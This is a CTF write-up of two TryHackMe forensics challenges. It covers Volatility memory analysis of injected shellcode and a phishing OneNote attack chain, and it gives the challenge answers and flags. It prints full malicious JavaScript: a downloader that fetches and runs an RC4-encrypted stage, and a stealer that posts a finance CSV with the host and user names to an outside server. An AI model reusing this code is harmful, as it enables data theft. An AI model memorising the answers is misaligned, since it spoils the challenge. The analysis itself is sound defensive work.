---
title: "It's Downtime!"
description: "Forensics Challenges in the Downtime Event on TryHackMe"
publishDate: "2026-10-25"
tags: ["downtime", "medium", "malware", "memory", "network", "thm"]
section: "posts"
draft: False
coverImage:
  src: "/images/DownTimeTHM/cert-downtime-section.webp"
  alt: "thumbnail"
---
I participated in It's Downtime organized by TryHackMe and ranked 579th — I found out about this event too late :v
![rank](/public/images/DownTimeTHM/ranking.png)
Here are two challenges that I found interesting:
# Day-O
![sumary](/images/Day0/brief.png)
## Walkthrough
I inspected the output of `pslist` and `cmdline` and identified a suspicious process named `ReviewClient.exe`.
![pslist](/images/Day0/pslist.png)
![cmdline](/images/Day0/cmdline.png)
I then examined the `malfind` output and identified shellcode in a private executable memory region of `ReviewClient.exe` process.

```shell
$ vol -f memory.mem windows.malfind --pid 6260 --dump

6260	ReviewClient.e	0x8e0000	0x8e0fff	VadS	PAGE_EXECUTE_READWRITE	1	1	Disabled	Function prologue	
55 89 e5 83 ec 18 31 f6 56 6a 63 66 68 78 65 68 U.....1.Vjcfhxeh
57 69 6e 45 89 65 fc 64 8b 5e 30 8b 5b 0c 8b 5b WinE.e.d.^0.[..[
14 8b 1b 8b 1b 8b 5b 10 89 5d f8 8b 43 3c 01 d8 ......[..]..C<..
8b 40 78 01 d8 8b 48 24 01 d9 89 4d f4 31 c9 41 .@x...H$...M.1.A	
0x8e0000:	push	ebp
0x8e0001:	mov	ebp, esp
0x8e0003:	sub	esp, 0x18
0x8e0006:	xor	esi, esi
0x8e0008:	push	esi
0x8e0009:	push	0x63
0x8e000b:	push	0x6578
0x8e000f:	push	0x456e6957
0x8e0014:	mov	dword ptr [ebp - 4], esp
0x8e0017:	mov	ebx, dword ptr fs:[esi + 0x30]
0x8e001b:	mov	ebx, dword ptr [ebx + 0xc]
0x8e001e:	mov	ebx, dword ptr [ebx + 0x14]
0x8e0021:	mov	ebx, dword ptr [ebx]
0x8e0023:	mov	ebx, dword ptr [ebx]
0x8e0025:	mov	ebx, dword ptr [ebx + 0x10]
0x8e0028:	mov	dword ptr [ebp - 8], ebx
0x8e002b:	mov	eax, dword ptr [ebx + 0x3c]
0x8e002e:	add	eax, ebx
0x8e0030:	mov	eax, dword ptr [eax + 0x78]
0x8e0033:	add	eax, ebx
0x8e0035:	mov	ecx, dword ptr [eax + 0x24]
0x8e0038:	add	ecx, ebx
0x8e003a:	mov	dword ptr [ebp - 0xc], ecx
0x8e003d:	xor	ecx, ecx
0x8e003f:	inc	ecx
```
![dissasm](/images/Day0/dissambler.png)
```
00000000 55                              PUSH EBP
00000001 89E5                            MOV EBP,ESP
00000003 83EC18                          SUB ESP,00000018
00000006 31F6                            XOR ESI,ESI
00000008 56                              PUSH ESI
00000009 6A63                            PUSH 00000063
0000000B 66687865                        PUSH 6578
0000000F 6857696E45                      PUSH 456E6957
00000014 8965FC                          MOV DWORD PTR [EBP-04],ESP
00000017 648B5E30                        MOV EBX,DWORD PTR FS:[ESI+30]
0000001B 8B5B0C                          MOV EBX,DWORD PTR [EBX+0C]
0000001E 8B5B14                          MOV EBX,DWORD PTR [EBX+14]
00000021 8B1B                            MOV EBX,DWORD PTR [EBX]
00000023 8B1B                            MOV EBX,DWORD PTR [EBX]
00000025 8B5B10                          MOV EBX,DWORD PTR [EBX+10]
00000028 895DF8                          MOV DWORD PTR [EBP-08],EBX
0000002B 8B433C                          MOV EAX,DWORD PTR [EBX+3C]
0000002E 01D8                            ADD EAX,EBX
00000030 8B4078                          MOV EAX,DWORD PTR [EAX+78]
00000033 01D8                            ADD EAX,EBX
00000035 8B4824                          MOV ECX,DWORD PTR [EAX+24]
00000038 01D9                            ADD ECX,EBX
0000003A 894DF4                          MOV DWORD PTR [EBP-0C],ECX
0000003D 31C9                            XOR ECX,ECX
0000003F 41                              INC ECX
00000040 C1E105                          SHL ECX,05
00000043 8B3C08                          MOV EDI,DWORD PTR [EAX+ECX]
00000046 01DF                            ADD EDI,EBX
00000048 897DF0                          MOV DWORD PTR [EBP-10],EDI
0000004B 8B501C                          MOV EDX,DWORD PTR [EAX+1C]
0000004E 01DA                            ADD EDX,EBX
00000050 8955EC                          MOV DWORD PTR [EBP-14],EDX
00000053 8B5814                          MOV EBX,DWORD PTR [EAX+14]
00000056 31C0                            XOR EAX,EAX
00000058 8B55F8                          MOV EDX,DWORD PTR [EBP-08]
0000005B 8B7DF0                          MOV EDI,DWORD PTR [EBP-10]
0000005E 8B75FC                          MOV ESI,DWORD PTR [EBP-04]
00000061 31C9                            XOR ECX,ECX
00000063 FC                              CLD
00000064 8B3C87                          MOV EDI,DWORD PTR [EDI+EAX*4]
00000067 01D7                            ADD EDI,EDX
00000069 6683C108                        ADD CX,0008
0000006D F3A6                            REP  CMPS BYTE PTR [EDI],BYTE PTR [ESI]
0000006F 7406                            JE 00000077
00000071 40                              INC EAX
00000072 39D8                            CMP EAX,EBX
00000074 72E5                            JB 0000005B
00000076 C3                              RET
00000077 8B4DF4                          MOV ECX,DWORD PTR [EBP-0C]
0000007A 89D3                            MOV EBX,EDX
0000007C 8B55EC                          MOV EDX,DWORD PTR [EBP-14]
0000007F 668B0441                        MOV AX,WORD PTR [ECX+EAX*2]
00000083 8B0482                          MOV EAX,DWORD PTR [EDX+EAX*4]
00000086 01D8                            ADD EAX,EBX
00000088 31C9                            XOR ECX,ECX
0000008A 51                              PUSH ECX
0000008B 89E1                            MOV ECX,ESP
0000008D 6866622525                      PUSH 25256266
00000092 6876667076                      PUSH 76706676
00000097 686690666C                      PUSH 6C669066
0000009C 6888667166                      PUSH 66716688
000000A1 68679C6668                      PUSH 68669C67
000000A6 6894668676                      PUSH 76866694
000000AB 68669A666D                      PUSH 6D669A66
000000B0 688C667F76                      PUSH 767F668C
000000B5 68678F666C                      PUSH 6C668F67
000000BA 6872667E76                      PUSH 767E6672
000000BF 686699666C                      PUSH 6C669966
000000C4 687A66899C                      PUSH 9C89667A
000000C9 686795666C                      PUSH 6C669567
000000CE 687A66898C                      PUSH 8C89667A
000000D3 68679E666C                      PUSH 6C669E67
000000D8 688C666F9C                      PUSH 9C6F668C
000000DD 68679F6668                      PUSH 68669F67
000000E2 6876667F76                      PUSH 767F6676
000000E7 68675A666D                      PUSH 6D665A67
000000EC 689C66768C                      PUSH 8C76669C
000000F1 686798666C                      PUSH 6C669867
000000F6 687A667676                      PUSH 7676667A
000000FB 686755666C                      PUSH 6C665567
00000100 686E668676                      PUSH 7686666E
00000105 68677D666D                      PUSH 6D667D67
0000010A 689466748C                      PUSH 8C746694
0000010F 6867896669                      PUSH 69668967

[...]
000050B 68948B8E91                      PUSH 918E8B94
00000510 6873947597                      PUSH 97759473
00000515 689D8A4552                      PUSH 52458A9D
0000051A 689191538A                      PUSH 8A539191
0000051F 6897988D8A                      PUSH 8A8D9897
00000524 6895949C8A                      PUSH 8A9C9495
00000529 49                              DEC ECX
0000052A 29E1                            SUB ECX,ESP
0000052C 802C0C25                        SUB BYTE PTR [ESP+ECX],25
00000530 E2FA                            LOOP 0000052C
00000532 802C2425                        SUB BYTE PTR [ESP],25
00000536 89E6                            MOV ESI,ESP
00000538 6A05                            PUSH 00000005
0000053A 56                              PUSH ESI
0000053B FFD0                            CALL EAX
0000053D 89EC                            MOV ESP,EBP
0000053F 5D                              POP EBP
00000540 C3                              RET
00000541 0000                            ADD BYTE PTR [EAX],AL
00000543 0000                            ADD BYTE PTR [EAX],AL
00000545 0000                            ADD BYTE PTR [EAX],AL
00000547 0000                            ADD BYTE PTR [EAX],AL
00000549 0000                            ADD BYTE PTR [EAX],AL
0000054B 0000                            ADD BYTE PTR [EAX],AL
0000054D 0000                            ADD BYTE PTR [EAX],AL
0000054F 00                              ADD BYTE PTR [EAX],AL
```

I then used `Speakeasy` to emulate the shellcode and inspect its API calls.

![speakaeasy](/images/Day0/speakeasy.png)

Decoding the Base64-encoded PowerShell command revealed the following script:
```powershell
$k=[Convert]::FromBase64String('fXFKcmfoirwa/SI4MMt018hA9nf/Fl++ycE0WV8G+qg=');
$b=[IO.File]::ReadAllBytes('review-cache.dat');
$a=[Security.Cryptography.Aes]::Create();
$a.Key=$k;
$a.IV=$b[0..15];
$a.Mode='CBC';
$a.Padding='PKCS7';
$d=$a.CreateDecryptor().TransformFinalBlock($b,16,$b.Length-16);[IO.File]::WriteAllBytes('review-cache.zip',$d)
```
This script decrypts `review-cache.dat` using `AES-256-CBC` with the following key: `7d714a7267e88abc1afd223830cb74d7c840f677ff165fbec9c134595f06faa8`
```bash
$ dd if=review-cache.dat bs=1 skip=16 count=512 status=none | openssl enc -d -aes-256-cbc -nosalt -K 7d714a7267e88abc1afd223830cb74d7c840f677ff165fbec9c134595f06faa8 -iv "$(xxd -p -l 16 review-cache.dat)" -out review-cache.zip
```
Finally, I extracted `review-cache.zip` and got the flag.
![flag](/images/Day0/flag.png)
## Indicators of Compromise (IOCs)

| Category | Indicator / Value |
| --- | --- |
| Suspicious process | `ReviewClient.exe` |
| Executable path | `C:\Users\s.reyes\Downloads\DocumentReview\ReviewClient.exe` |
| Resolved Windows API | `WinExec` |
| Child-process command pattern | `powershell.exe -NoProfile -EncodedCommand` |
| Encrypted input filename | `review-cache.dat` |
| Encryption details | `AES-256-CBC`, `PKCS7`, first **16 bytes** of `.dat` used as IV |
## MITRE ATT&CK Mapping

| ATT&CK ID | Technique / Sub-technique |
| --- | --- |
| [T1027.009](https://attack.mitre.org/techniques/T1027/009/) | Obfuscated Files or Information: **Embedded Payloads** |
| [T1027.007](https://attack.mitre.org/techniques/T1027/007/) | Obfuscated Files or Information: **Dynamic API Resolution** |
| [T1027.010](https://attack.mitre.org/techniques/T1027/010/) | Obfuscated Files or Information: **Command Obfuscation** |
| [T1059.001](https://attack.mitre.org/techniques/T1059/001/) | Command and Scripting Interpreter: **PowerShell** |
| [T1106](https://attack.mitre.org/techniques/T1106/) | **Native API** |
| [T1140](https://attack.mitre.org/techniques/T1140/) | **Deobfuscate/Decode Files or Information** |
| [T1027.013](https://attack.mitre.org/techniques/T1027/013/) | Obfuscated Files or Information: **Encrypted/Encoded File** |
| [T1027.003](https://attack.mitre.org/techniques/T1027/003/) | Obfuscated Files or Information: **Steganography** |

## Q&A
### Q1: Which executable contains the suspicious payload?
Answer: `ReviewClient.exe`
### Q2: What is the starting virtual address of its private executable memory region?
Based on `malfind` output. <br>
Answer: `0x8e0000`
### Q3: Which file associated with the process also contains the same payload?
Answer: `review-cover.png`
### Q4: Which MITRE ATT&CK sub-technique best describes how the payload is stored in the recovered PNG file?
Answer: [T1027.009](https://attack.mitre.org/techniques/T1027/009/)
### Q5: Which Windows API does the payload call to launch its next stage?
Answer: `kernel32.WinExec`
### Q6: What encryption key does the decoded stage use to decrypt the document cache?
Answer: `7d714a7267e88abc1afd223830cb74d7c840f677ff165fbec9c134595f06faa8`
### Q7: What is the flag?
Answer: `THM{2b3cc75adab999202e1879af542b2c11}`

# The Waiting Room
![sumary](/images/DownTimeTHM/brief.png)
## 1. Attack Chain Analysis
![email](/images/DownTimeTHM/eml.png)
The email contains attachment `Remittance.one` and in this `Microsoft OneNote`, I found suspicious javascript
![hta](/images/DownTimeTHM/malicious_script.png)
```js
var entries = [
    "746a6174750b17617475716d6d69170f1709",
    "6a5a4b50494d50575e177f50555c6a404a4d5c54765b535c5a4d",
    "6e6a5a4b50494d176a515c5555",
    "514d4d4903161649564b4d585517545c4b505d505857174d5154030109010916584a4a5c4d4a164b5c54504d4d58575a5c144f0b1749575e",
    "1c75767a78757869697d786d781c",
    "65745c4b505d505857",
    "654b5c5a5c50494d17534a",
    "7e7c6d",
    "5a4a5a4b50494d175c415c1916167b191616775655565e5619",
    "0a5a0e58015a01010d0f0f5f0c5b010f005b5c58080c5f0a0a0a5c0a5b5c0908",
    "746b140f08090f14090b01"
];

function value(i) {
    var h = entries[i],
        r = "";

    for (var n = 0; n < h.length; n += 2) {
        r += String.fromCharCode(
            parseInt(h.substr(n, 2), 16) ^ 57
        );
    }

    return r;
}

function transform(a, k) {
    var s = [],
        j = 0,
        i,
        t,
        o = [];

    for (i = 0; i < 256; i++) {
        s[i] = i;
    }

    for (i = 0; i < 256; i++) {
        j = (j + s[i] + k[i % k.length]) & 255;

        t = s[i];
        s[i] = s[j];
        s[j] = t;
    }

    i = 0;
    j = 0;

    for (var n = 0; n < a.length; n++) {
        i = (i + 1) & 255;
        j = (j + s[i]) & 255;

        t = s[i];
        s[i] = s[j];
        s[j] = t;

        o.push(a[n] ^ s[(s[i] + s[j]) & 255]);
    }

    return o;
}

function loadReceipt() {
    try {
        var x = new ActiveXObject(value(0)),
            f = new ActiveXObject(value(1)),
            w = new ActiveXObject(value(2));

        x.open(value(7), value(3), false);
        x.send();

        if (x.status != 200) {
            return;
        }

        var b = new VBArray(x.responseBody).toArray(),
            k = [],
            h = value(9);

        for (var i = 0; i < h.length; i += 2) {
            k.push(parseInt(h.substr(i, 2), 16));
        }

        var p = transform(b, k),
            d = w.ExpandEnvironmentStrings(value(4)) + value(5);

        if (!f.FolderExists(d)) {
            f.CreateFolder(d);
        }

        var n = d + value(6),
            s = f.CreateTextFile(n, true, false),
            text = "";

        for (var i = 0; i < p.length; i++) {
            text += String.fromCharCode(p[i]);
        }

        s.Write('var cacheToken="' + h + '";\n' + text);
        s.Close();

        w.Run(
            value(8) + '"' + n + '" ' + value(10),
            0,
            true
        );
    } catch (e) {}

    window.close();
}
```
This script downloads an encrypted payload disguised as PNG file from `http://portal.meridian.thm:8080/assets/remittance-v2.png` then decrypt using `RC4` with the key `3c7a8c88466f5b869bea15f333e3be01` and saves it as `%LOCALAPPDATA%\Meridian\receipt.js` and executes it using `cscript.exe //B //Nologo`, with `MR-6106-028` as an argument.

![pcap](/images/DownTimeTHM/pcap.png)
From `incident.pcap` extracting and decrypt `remittance-v2.png` then we got another js file:
```js
var args = WScript.Arguments;

var shell = new ActiveXObject("WScript." + "Shell"),
    fs = new ActiveXObject("Scripting." + "FileSystemObject");

var source =
    shell.ExpandEnvironmentStrings("%USERPROFILE%") +
    "\\Documents\\Finance\\payment-register.csv";

if (args.length != 1 || !fs.FileExists(source)) {
    WScript.Quit(0);
}

var h = cacheToken,
    k = [];

for (var n = 0; n < h.length; n += 2) {
    k.push(parseInt(h.substr(n, 2), 16));
}

var handle = fs.OpenTextFile(source, 1, false),
    content = handle.ReadAll();

handle.Close();

var input = [];

for (var n = 0; n < content.length; n++) {
    input.push(content.charCodeAt(n) & 255);
}

function transform(a, k) {
    var s = [],
        j = 0,
        i,
        t,
        o = [];

    for (i = 0; i < 256; i++) {
        s[i] = i;
    }

    for (i = 0; i < 256; i++) {
        j = (j + s[i] + k[i % k.length]) & 255;

        t = s[i];
        s[i] = s[j];
        s[j] = t;
    }

    i = 0;
    j = 0;

    for (var n = 0; n < a.length; n++) {
        i = (i + 1) & 255;
        j = (j + s[i]) & 255;

        t = s[i];
        s[i] = s[j];
        s[j] = t;

        o.push(a[n] ^ s[(s[i] + s[j]) & 255]);
    }

    return o;
}

function b64(a) {
    var alphabet =
            "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/",
        s = "";

    for (var n = 0; n < a.length; n += 3) {
        var v =
            (a[n] << 16) |
            ((a[n + 1] || 0) << 8) |
            (a[n + 2] || 0);

        s +=
            alphabet.charAt((v >>> 18) & 63) +
            alphabet.charAt((v >>> 12) & 63) +
            (n + 1 < a.length ? alphabet.charAt((v >>> 6) & 63) : "=") +
            (n + 2 < a.length ? alphabet.charAt(v & 63) : "=");
    }

    return s;
}

function q(s) {
    return '"' + s.replace(/\\/g, "\\\\").replace(/"/g, '\\"') + '"';
}

var envelope =
    '{"reference":' + q(args.Item(0)) +
    ',"workstation":' + q(shell.ExpandEnvironmentStrings("%COMPUTERNAME%")) +
    ',"user":' + q(shell.ExpandEnvironmentStrings("%USERNAME%")) +
    ',"document":' + q(fs.GetFileName(source)) +
    ',"data":' + q(b64(transform(input, k))) +
    '}';

var request = new ActiveXObject("MSXML2." + "XMLHTTP.6.0");

request.open(
    "POST",
    "http://portal.meridian.thm:8080/api/receipt",
    false
);

request.setRequestHeader("Content-Type", "application/json");
request.send(envelope);
```
The script reads `payment-register.csv`, encrypts its contents using `RC4` with previous key, and Base64-encodes the result. It then sends the data, along with the computer name and username, via an HTTP POST request to `http://portal.meridian.thm:8080/api/receipt`.
Extract the data field from the JSON file, decode it from Base64, then decrypt it using RC4 with the hex key 3c7a8c88466f5b869bea15f333e3be01.
![cyberchef](/images/DownTimeTHM/cyberchef.png)

## 2. Indicators of Compromise
| Type | Indicator |
|---|---|
| Domain | `portal[.]meridian[.]thm` |
| Payload URL | `hxxp://portal[.]meridian[.]thm:8080/assets/remittance-v2.png` |
| Exfiltration URL | `hxxp://portal[.]meridian[.]thm:8080/api/receipt` |
| OneNote filename | `Remittance.one` |
| Embedded HTA SHA256 | `e3e53f2e21df0b56eeb62d50146c4d69eb8cbc1bab5b8ba13f8ba5859870f6b3` |
| Dropped file | `%LOCALAPPDATA%\Meridian\receipt.js` |
| RC4 key (hex) | `3c7a8c88466f5b869bea15f333e3be01` |
| Execution argument | `MR-6106-028` |
| Target file | `%USERPROFILE%\Documents\Finance\payment-register.csv` |
## 3. MITRE ATT&CK Mapping

| Technique ID | Technique |
|---|---|
| T1566.001 | Phishing: Spearphishing Attachment |
| T1204.002 | User Execution: Malicious File |
| T1036.002 | Masquerading: Right-to-Left Override |
| T1218.005 | System Binary Proxy Execution: Mshta |
| T1059.007 | Command and Scripting Interpreter: JavaScript |
| T1027 | Obfuscated Files or Information |
| T1140 | Deobfuscate/Decode Files or Information |
| T1105 | Ingress Tool Transfer |
| T1005 | Data from Local System |
| T1041 | Exfiltration Over C2 Channel |
## 4. QnA
### Q1: What is the SHA-256 hash of the embedded attachment that initiated the suspicious activity?
```shell
$ dd if=Remittance.one of=extracted.hta bs=1 skip=$((0x30B4)) count=$((0x74A)) status=none

$ sha256sum extracted.hta
e3e53f2e21df0b56eeb62d50146c4d69eb8cbc1bab5b8ba13f8ba5859870f6b3
```
Answer: `e3e53f2e21df0b56eeb62d50146c4d69eb8cbc1bab5b8ba13f8ba5859870f6b3`
### Q2: Which Unicode code point was used to disguise that attachment’s displayed filename? 
![utf](/images/DownTimeTHM/utf.png)
The UTF-16LE output shows the attachment split into `Remittance_` and `fdp.hta` suggesting a non printable character between them. This is consistent with `Right-to-Left Override` (RLO) filename spoofing: inserting `U+202E` before `fdp.hta` which can make the filename appear as `Remittance_ath.pdf`.
Answer: `U+202E`
### Q3: Which hostname served the downloaded stage?
Answer: `portal.meridian.thm`
### Q4: What was the process ID of the interpreter that executed the downloaded script?
![execute](/images/DownTimeTHM/execute.png)
Answer: `1996`
### Q5: What encryption key protected the document transferred from the workstation?
Answer: `3c7a8c88466f5b869bea15f333e3be01`
### Q6: What is the SHA-256 hash of the document transferred from the workstation?
Answer: `c19c4964c2a77872c49750cc1c2dd443b48fba984b41988aec6fbc780faed09a`